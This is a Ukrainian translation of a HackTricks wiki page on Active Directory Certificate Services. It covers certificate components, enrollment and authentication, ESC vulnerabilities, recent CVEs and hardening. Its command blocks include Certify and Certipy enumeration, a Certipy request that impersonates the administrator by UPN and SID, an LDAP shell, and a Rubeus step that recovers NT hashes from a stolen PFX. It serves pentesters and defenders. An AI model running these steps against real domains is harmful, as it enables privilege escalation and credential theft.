# <span class="translation-source-anchor" id="ad-certificates"></span>Сертифікати AD

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Вступ

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>Компоненти сертифіката

- **Суб’єкт** сертифіката позначає його власника.
- **Відкритий ключ** пов’язаний із ключем, що зберігається в таємниці, аби пов’язати сертифікат із його законним власником.
- **Період дії**, визначений датами **NotBefore** і **NotAfter** , позначає термін чинності сертифіката.
- Унікальний **серійний номер**, наданий центром сертифікації (CA), ідентифікує кожен сертифікат.
- **Видавець** — це центр сертифікації (CA), який видав сертифікат.
- **SubjectAlternativeName** дає змогу додавати для суб’єкта інші імена, що забезпечує гнучкішу ідентифікацію.
- **Основні обмеження** визначають, чи призначений сертифікат для центру сертифікації (CA) або кінцевого об’єкта, а також установлюють обмеження щодо використання.
- **Розширені призначення ключа (EKU)** визначають конкретні цілі сертифіката, як-от підписування коду або шифрування електронної пошти, за допомогою ідентифікаторів об’єктів (OID).
- **Алгоритм підпису** визначає спосіб підписування сертифіката.
- **Підпис**, створений за допомогою закритого ключа видавця, гарантує автентичність сертифіката.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>Особливі зауваження

- **Альтернативні імена суб’єкта (SAN)** розширюють сферу застосування сертифіката на кілька ідентичностей, що особливо важливо для серверів із кількома доменами. Безпечні процеси видавання мають вирішальне значення, щоб уникнути ризику видання себе за іншу особу зловмисниками, які маніпулюють специфікацією SAN.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Центри сертифікації (CA) в Active Directory (AD)

AD CS розпізнає сертифікати CA в лісі AD через спеціальні контейнери, кожен із яких виконує окрему функцію:<sup>[[4]](#references)</sup>

- Контейнер **Certification Authorities** містить сертифікати довірених кореневих CA.
- Контейнер **Enrolment Services** містить відомості про корпоративні CA та їхні шаблони сертифікатів.
- Об’єкт **NTAuthCertificates** містить сертифікати CA, уповноважені для автентифікації в AD.
- Контейнер **AIA (Authority Information Access)** забезпечує перевірку ланцюжка сертифікатів за допомогою проміжних сертифікатів CA та перехресних сертифікатів CA.

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>Отримання сертифіката: процес подання запиту на сертифікат клієнтом

1. Процес запиту починається з пошуку клієнтами корпоративного CA.
2. Після створення пари відкритого й закритого ключів формується CSR, що містить відкритий ключ та інші відомості.
3. ЦС оцінює CSR відповідно до доступних шаблонів сертифікатів і видає сертифікат на основі дозволів шаблону.
4. Після схвалення ЦС підписує сертифікат своїм закритим ключем і повертає його клієнту.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>Шаблони сертифікатів

Ці шаблони, визначені в AD, описують параметри й дозволи для видачі сертифікатів, зокрема дозволені EKU та права на реєстрацію або зміну, що має вирішальне значення для керування доступом до служб сертифікатів.<sup>[[4]](#references)</sup>

**Версія схеми шаблону має значення.** У застарілих шаблонах **v1** (наприклад, у вбудованому шаблоні **WebServer** ) бракує кількох сучасних засобів контролю. Дослідження **ESC15/EKUwu** показало, що в **шаблонах v1** запитувач може вбудувати в CSR **політики застосунків/EKU** , які мають **пріоритет над** налаштованими в шаблоні EKU, що дає змогу отримати сертифікати для автентифікації клієнта, агента реєстрації або підписування коду, маючи лише права на реєстрацію. Надавайте перевагу шаблонам **v2/v3**, видаляйте шаблони v1 за замовчуванням або замінюйте їх, а також суворо обмежуйте EKU відповідно до призначення.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>Реєстрація сертифіката

Процес реєстрації сертифікатів починається з того, що адміністратор **створює шаблон сертифіката**, який потім **публікує** корпоративний центр сертифікації (ЦС). Завдяки цьому шаблон стає доступним для реєстрації клієнтами. Для цього назву шаблону додають до поля `certificatetemplates` об’єкта Active Directory.<sup>[[4]](#references)</sup>

Щоб клієнт міг запросити сертифікат, йому потрібно надати **права на реєстрацію** . Ці права визначаються дескрипторами безпеки шаблону сертифіката та самого корпоративного ЦС. Щоб запит було успішно виконано, дозволи потрібно надати в обох місцях.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>Права на реєстрацію в шаблоні

Ці права визначаються за допомогою записів керування доступом (ACE), які задають такі дозволи:<sup>[[4]](#references)</sup>

- Права **Certificate-Enrollment** і **Certificate-AutoEnrollment** , кожне з яких пов’язане з певним GUID.
- **ExtendedRights** — надає всі розширені дозволи.
- **FullControl/GenericAll** — надає повний контроль над шаблоном.

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>Права на реєстрацію в корпоративному ЦС

Права ЦС визначені в його дескрипторі безпеки, доступному через консоль керування центром сертифікації. Деякі параметри навіть дають користувачам із низькими привілеями віддалений доступ, що може становити загрозу безпеці.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>Додаткові засоби контролю видачі

Можуть застосовуватися певні засоби контролю, зокрема:<sup>[[4]](#references)</sup>

- **Схвалення керівником**: запити переходять у стан очікування, доки їх не схвалить менеджер сертифікатів.
- **Агенти реєстрації та авторизовані підписи**: визначають кількість підписів, необхідних у CSR, і потрібні ідентифікатори об’єктів політик застосунків (OID).

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>Способи запиту сертифікатів

Сертифікати можна запитати через:<sup>[[4]](#references)</sup>

1. **Протокол реєстрації клієнтських сертифікатів Windows** (MS-WCCE) за допомогою інтерфейсів DCOM.
2. **Віддалений протокол ICertPassage** (MS-ICPR) через іменовані канали або TCP/IP.
3. **Вебінтерфейс реєстрації сертифікатів** за наявності встановленої ролі «Вебреєстрація центру сертифікації».
4. **Служба реєстрації сертифікатів** (CES) разом зі службою політики реєстрації сертифікатів (CEP).
5. **Служба реєстрації мережевих пристроїв** (NDES) для мережевих пристроїв із використанням простого протоколу реєстрації сертифікатів (SCEP).

Користувачі Windows також можуть запитувати сертифікати через графічний інтерфейс (`certmgr.msc` або `certlm.msc`) чи інструменти командного рядка (`certreq.exe` або команду PowerShell `Get-Certificate`).

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>Автентифікація за сертифікатами

Active Directory (AD) підтримує автентифікацію за сертифікатами, переважно з використанням протоколів **Kerberos** і **захищеного каналу (Schannel)** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Процес автентифікації Kerberos

У процесі автентифікації Kerberos запит користувача на отримання квитка на надання квитків (TGT) підписується за допомогою **закритого ключа** сертифіката користувача. Контролер домену виконує низку перевірок цього запиту, зокрема перевіряє **чинність** сертифіката, його **ланцюжок** і **статус відкликання**. Перевірки також охоплюють підтвердження того, що сертифікат походить із надійного джерела, а видавець наявний у **сховищі сертифікатів NTAUTH**. Успішне проходження перевірок призводить до видачі TGT. Об’єкт **`NTAuthCertificates`** в AD, розташований за адресою:

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

має ключове значення для встановлення довіри під час автентифікації за сертифікатами.<sup>[[4]](#references)</sup>

Після розгортання **KB5014754** сучасна автентифікація Kerberos за сертифікатами залежить переважно від **надійності прив’язування**, а не лише від EKU.<sup>[[2]](#references)</sup> У захищених лісах:

- Сертифіката, що містить лише **UPN/DNS SAN** , може бути вже недостатньо для входу.
- KDC надає перевагу **надійному прив’язуванню**, зазвичай за допомогою **розширення безпеки SID** (`1.3.6.1.4.1.311.25.2`) або надійного явного зіставлення в `altSecurityIdentities`.
- Якщо сертифікату бракує надійного зіставлення, контролери домену реєструють подію **Kdcsvc Event ID 39/41** у режимі сумісності, а в режимі примусового застосування відмовляють в автентифікації.
- У комбінованих сценаріях атак важливі **ESC9/ESC16** , оскільки вони видаляють розширення SID із виданих сертифікатів; після цього оператори покладаються на явні зіставлення або формати SID у URL SAN, якщо це підтримується сценарієм атаки.

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>Автентифікація через захищений канал (Schannel)

Schannel забезпечує захищені TLS/SSL-з’єднання, у яких під час рукостискання клієнт пред’являє сертифікат, який, якщо його успішно перевірено, надає доступ.<sup>[[5]](#references)</sup> Зіставлення сертифіката з обліковим записом AD може відбуватися, зокрема, за допомогою функції **S4U2Self** Kerberos або **альтернативного імені суб’єкта (SAN)** сертифіката.<sup>[[4]](#references)</sup>

Schannel також є практичним запасним варіантом, коли **PKINIT** недоступний. Наприклад, якщо контролер домену не має відповідного сертифіката **Smart Card Logon** , інструменти `certipy auth`/PKINIT можуть не отримати TGT, але цей самий сертифікат усе одно може бути придатним для автентифікації та операцій LDAP через **LDAPS** або **LDAP StartTLS** .

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>Перерахування служб сертифікатів AD

Служби сертифікатів AD можна перерахувати за допомогою запитів LDAP, щоб отримати відомості про **корпоративні центри сертифікації (CA)** та їхні конфігурації. Це доступно будь-якому автентифікованому користувачеві домену без спеціальних привілеїв.<sup>[[4]](#references)</sup> Такі інструменти, як **[Certify](https://github.com/GhostPack/Certify)** і **[Certipy](https://github.com/ly4k/Certipy)** використовуються для перерахування та оцінювання вразливостей у середовищах AD CS.<sup>[[6]](#references)</sup>

Команди для використання цих інструментів:

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Прапорці перерахування Certify та PKINIT за допомогою Rubeus

Наведені варіанти команд Certify зберігають окремі фільтри та параметри виведення.<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

Rubeus також може використовувати захищений паролем сертифікат PFX для автентифікації PKINIT і запиту TGT. Необов’язковий перемикач `/getcredentials` запитує службовий квиток U2U та намагається відновити NT-хеш облікового запису:<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

Про зловживання шаблонами та CA, специфічне для ESC, див. [Підвищення привілеїв у домені AD CS](ad-certificates/domain-escalation.md).

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>Останні вразливості та оновлення безпеки (2022–2025)

| Рік | Ідентифікатор / Назва | Вплив | Основні висновки |
|------|-----------|--------|----------------|
| 2022 | **CVE-2022-26923** — «Certifried» / ESC6 | *Підвищення привілеїв* шляхом підміни сертифікатів облікових записів комп’ютерів під час PKINIT. | Виправлення включено до оновлень безпеки від **10 травня 2022 року** . Засоби аудиту та контролю надійного зіставлення впроваджено в **KB5014754**; тепер середовища мають працювати в режимі *повного застосування* .  |
| 2023 | **CVE-2023-35350 / 35351** | *Віддалене виконання коду* в ролях AD CS Web Enrollment (certsrv) і CES. | Загальнодоступних PoC небагато, але вразливі компоненти IIS часто доступні у внутрішній мережі. Виправлення випущено в межах оновлень за **липень 2023 року** .  |
| 2024 | **CVE-2024-49019** — «EKUwu» / ESC15 | Для **шаблонів версії 1** запитувач із правами на реєстрацію може додати до CSR **політики застосунків/EKU** , які мають пріоритет над EKU шаблону, унаслідок чого видаються сертифікати для автентифікації клієнтів, агента реєстрації або підписування коду. | Виправлення випущено **12 листопада 2024 року**. Замініть шаблони версії 1 (наприклад, типовий WebServer) або зробіть їх застарілими, обмежте EKU відповідно до призначення та обмежте права на реєстрацію. |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Графік посилення захисту Microsoft (KB5014754)

Microsoft запровадила поетапне розгортання у три етапи (Сумісність → Аудит → Примусове застосування), щоб відмовитися від слабких неявних зіставлень у автентифікації Kerberos за сертифікатами. Починаючи з **11 лютого 2025 року**, контролери домену автоматично переходять у режим **повного примусового застосування** , якщо значення реєстру `StrongCertificateBindingEnforcement` не задано. Пізніше Microsoft оновила графік, щоб повернення до режиму сумісності залишалося можливим до оновлення системи безпеки від **9 вересня 2025 року** .<sup>[[2]](#references)</sup> Адміністраторам слід:

1. Оновити всі контролери домену та сервери AD CS (до випуску за травень 2022 року або пізніше).
2. Відстежувати події з ID 39/41 щодо слабких зіставлень на етапі *аудиту* .
3. Повторно видати сертифікати автентифікації клієнтів із новим **розширенням SID** або налаштувати надійні зіставлення вручну до того, як примусове застосування заблокує слабкі зіставлення.

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>Примітки для операторів захищених лісів доменів

- **У середовищах 2025 року й пізніших ESC1/ESC6 уже не вичерпують проблему** . Якщо ви запитуєте сертифікат для іншого суб’єкта, зазвичай також потрібен артефакт надійного зіставлення, як-от розширення SID або явне зіставлення.
- **ESC15 (EKUwu)** переважно корисна в середовищах без виправлень, оскільки перетворює нешкідливі шаблони **v1** , як-от **WebServer** , на сертифікати, придатні для автентифікації або ролі агента реєстрації, шляхом впровадження **політик застосунків**. Kerberos PKINIT і далі перевіряє EKU, але **LDAP Schannel** також враховує політики застосунків, тож зловживання через LDAP залишається актуальним.<sup>[[1]](#references)</sup>
- **ESC16** — це параметр на рівні центру сертифікації: якщо центр сертифікації глобально вимикає розширення безпеки SID, поведінка зіставлення для всіх виданих сертифікатів стає слабшою, якщо тільки ланцюжок атаки не впроваджує SID в іншому підтримуваному форматі.
- **Права ESC7 відрізняються:** дозвіл центру сертифікації `ManageCA` може дозволяти змінювати такі параметри, як `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6), тоді як `ManageCertificates` визначає можливість схвалювати запити. Явна заборона прав керування сертифікатами може блокувати цей спосіб схвалення, навіть якщо також надано дозвіл; перш ніж поєднувати параметри та шаблони, оцініть фактичні ACL центру сертифікації. Див. [оцінювання ACL центру сертифікації від Microsoft](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting).

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>Удосконалення виявлення та посилення захисту

* **Датчик AD CS у Defender for Identity (2023–2024)** тепер надає оцінки стану захищеності для ESC1–ESC8/ESC11 і генерує сповіщення в реальному часі, наприклад *«Видача сертифіката контролера домену для вузла, який не є контролером домену»* (ESC8) і *«Заборонити реєстрацію сертифікатів із довільними політиками застосунків»* (ESC15). Розгорніть датчики на всіх серверах AD CS, щоб скористатися цими можливостями виявлення.<sup>[[3]](#references)</sup>
* Вимкніть параметр **«Указувати в запиті»** в усіх шаблонах або суворо обмежте його використання; надавайте перевагу явно визначеним значенням SAN/EKU.
* Вилучіть із шаблонів **Any Purpose** або **No EKU** , якщо це не є абсолютно необхідним (усуває сценарії ESC2).
* Вимагайте **схвалення керівника** або використовуйте спеціалізовані процеси агента реєстрації для чутливих шаблонів (наприклад, WebServer / CodeSigning).
* Обмежте доступ до вебреєстрації (`certsrv`) і кінцевих точок CES/NDES довіреними мережами або налаштуйте автентифікацію за сертифікатом клієнта.
* Примусово ввімкніть шифрування реєстрації через RPC (`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`) для пом’якшення ESC11 (ретрансляція RPC). Цей параметр **типово ввімкнено**, але для застарілих клієнтів його часто вимикають, що знову створює ризик ретрансляції.
* Захистіть кінцеві точки реєстрації на базі **IIS** (CES/Certsrv): за можливості вимкніть NTLM або вимагайте HTTPS + Extended Protection, щоб блокувати ретрансляцію ESC8.

Оцініть ESC11 на хості, де запущено CA; це може бути сервер — учасник домену, а не контролер домену. Перевірте активний параметр `InterfaceFlags` центру сертифікації за шляхом `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration`; якщо значення відсутнє або його неможливо прочитати, результат невідомий — це не доводить, що шифрування RPC вимкнено. Скинутий біт `IF_ENFORCEENCRYPTICERTREQUEST` — це підказка щодо конфігурації, для якої все ще потрібні доступна кінцева точка RPC реєстрації, облікові дані, які можна примусово використати, і придатний шаблон сертифіката. Для ESC8 самого лише виклику автентифікації NTLM через HTTP недостатньо: переконайтеся, що існує працездатна кінцева точка реєстрації.

---

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [EKUwu: не просто ще один ESC AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754: зміни автентифікації на основі сертифікатів на контролерах домену Windows](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [Оцінювання стану безпеки сертифікатів — Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [Certified Pre-Owned: зловживання службами сертифікатів Active Directory](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [Що таке автентифікація клієнта SSL/TLS і як вона працює?](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
